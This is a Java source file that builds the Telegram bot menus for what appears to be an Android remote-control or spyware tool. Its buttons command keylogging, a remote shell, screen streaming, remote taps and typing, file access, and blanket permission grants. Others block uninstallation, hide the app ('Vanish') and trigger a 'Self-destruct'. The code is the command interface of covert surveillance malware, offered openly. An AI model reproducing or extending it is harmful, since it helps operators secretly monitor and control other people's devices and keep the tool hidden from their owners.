package com.zaka.nexus.tg;

import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Inline keyboard builders.
 *
 * <p>Telegram gives 8 buttons per row and a 64-byte cap on callback data. Both
 * limits are real: a callback that overflows is silently truncated by the
 * server and then dispatches to the wrong handler, which is a miserable bug to
 * find. Every builder here stays inside the budget, and callback data is a
 * short verb plus an optional short id — never a path, never JSON.
 */
public final class TgMenus {

    private TgMenus() {
    }

    /** Maximum callback payload the Bot API accepts. */
    public static final int MAX_CB = 64;

    /* ------------------------------------------------------------------ */
    /* primitives                                                          */
    /* ------------------------------------------------------------------ */

    public static JSONObject button(String text, String data) {
        JSONObject b = new JSONObject();
        try {
            b.put("text", text);
            b.put("callback_data", safe(data));
        } catch (Throwable ignored) {
        }
        return b;
    }

    public static JSONObject urlButton(String text, String url) {
        JSONObject b = new JSONObject();
        try {
            b.put("text", text);
            b.put("url", url);
        } catch (Throwable ignored) {
        }
        return b;
    }

    /** Wrap rows into the reply_markup object. */
    public static String keyboard(JSONArray... rows) {
        JSONObject o = new JSONObject();
        try {
            JSONArray all = new JSONArray();
            for (JSONArray r : rows) {
                if (r != null && r.length() > 0) all.put(r);
            }
            o.put("inline_keyboard", all);
        } catch (Throwable ignored) {
        }
        return o.toString();
    }

    public static JSONArray row(JSONObject... buttons) {
        JSONArray a = new JSONArray();
        for (JSONObject b : buttons) {
            if (b != null) a.put(b);
        }
        return a;
    }

    public static String safe(String data) {
        if (data == null) return "";
        return data.length() <= MAX_CB ? data : data.substring(0, MAX_CB);
    }

    /* ------------------------------------------------------------------ */
    /* screens                                                             */
    /* ------------------------------------------------------------------ */

    public static String main() {
        return keyboard(
                row(button("📱 Device", "d"),
                        button("🖥 Screen", "sc"),
                        button("🎮 Control", "ct")),
                row(button("📁 Files", "f"),
                        button("📦 Apps", "ap"),
                        button("⌨️ Shell", "sh")),
                row(button("🔑 Keylog", "k"),
                        button("🔐 Perms", "p"),
                        button("⚙️ System", "s")),
                row(button("🛡 Guard", "g"),
                        button("📊 Status", "st"),
                        button("❓ Help", "h"))
        );
    }

    public static String device() {
        return keyboard(
                row(button("🔄 Refresh", "d"),
                        button("📋 Copy all", "d:copy")),
                row(button("🔋 Battery", "d:batt"),
                        button("📶 Network", "d:net"),
                        button("💾 Storage", "d:stor")),
                row(button("« Menu", "m"))
        );
    }

    public static String screen() {
        return keyboard(
                row(button("▶️ Start P2P", "sc:start"),
                        button("⏹ Stop", "sc:stop")),
                row(button("📸 Screenshot", "sc:shot"),
                        button("📊 Stream stats", "sc:stat")),
                row(button("🔗 Offer endpoint", "sc:offer"),
                        button("🔧 Quality", "sc:q")),
                row(button("« Menu", "m"))
        );
    }

    public static String quality() {
        return keyboard(
                row(button("Low · 30%", "sc:q:30"),
                        button("Balanced · 55%", "sc:q:55"),
                        button("Sharp · 75%", "sc:q:75")),
                row(button("Smooth 15fps", "sc:q:15"),
                        button("Fast 24fps", "sc:q:24"),
                        button("Max 30fps", "sc:q:30f")),
                row(button("« Screen", "sc"))
        );
    }

    public static String control() {
        return keyboard(
                row(button("⬅️ Back", "ct:back"),
                        button("🏠 Home", "ct:home"),
                        button("🗂 Recents", "ct:rec")),
                row(button("🔔 Notifications", "ct:notif"),
                        button("🔒 Lock", "ct:lock"),
                        button("🔓 Wake", "ct:wake")),
                row(button("⌨️ Type text…", "ct:type"),
                        button("👆 Tap…", "ct:tap")),
                row(button("« Menu", "m"))
        );
    }

    public static String files(String path) {
        return keyboard(
                row(button("⬆️ Up", "f:up"),
                        button("🏠 Home", "f:~"),
                        button("📂 sdcard", "f:/sdcard")),
                row(button("🔍 Search…", "f:find"),
                        button("📦 Archive (7z)", "f:7z")),
                row(button("📥 Upload to device", "f:up:how")),
                row(button("« Menu", "m"))
        );
    }

    public static String apps() {
        return keyboard(
                row(button("📋 List all", "ap:list"),
                        button("🔍 Search…", "ap:find")),
                row(button("👤 User apps", "ap:user"),
                        button("⚙️ System apps", "ap:sys")),
                row(button("« Menu", "m"))
        );
    }

    public static String perms() {
        return keyboard(
                row(button("🔄 Refresh", "p"),
                        button("🚀 Grant all", "p:grant")),
                row(button("🛡 Activate admin", "p:admin"),
                        button("👁 Overlay", "p:overlay")),
                row(button("🔋 Battery", "p:batt"),
                        button("📁 All files", "p:files")),
                row(button("⏱ Benchmark", "p:bench")),
                row(button("« Menu", "m"))
        );
    }

    public static String system() {
        return keyboard(
                row(button("📡 Radios", "s:radio"),
                        button("🔊 Volume", "s:vol")),
                row(button("🎵 Media", "s:media"),
                        button("⚙️ Settings", "s:set")),
                row(button("🧹 Security sweep", "s:sweep"),
                        button("💀 Self-destruct", "s:die")),
                row(button("« Menu", "m"))
        );
    }

    public static String guard() {
        return keyboard(
                row(button("🛡 Admin status", "g:stat"),
                        button("✅ Activate", "g:on")),
                row(button("🚫 Block uninstall", "g:block"),
                        button("🔁 Re-request", "g:rereq")),
                row(button("🕶 Vanish", "g:vanish"),
                        button("👁 Reappear", "g:appear")),
                row(button("« Menu", "m"))
        );
    }

    public static String status() {
        return keyboard(
                row(button("🔄 Refresh", "st"),
                        button("📈 Live", "st:live")),
                row(button("« Menu", "m"))
        );
    }

    public static String confirm(String yes, String no) {
        return keyboard(row(button("✅ Yes", safe(yes)), button("❌ No", safe(no))));
    }

    public static String back(String target) {
        return keyboard(row(button("« Back", safe(target))));
    }
}
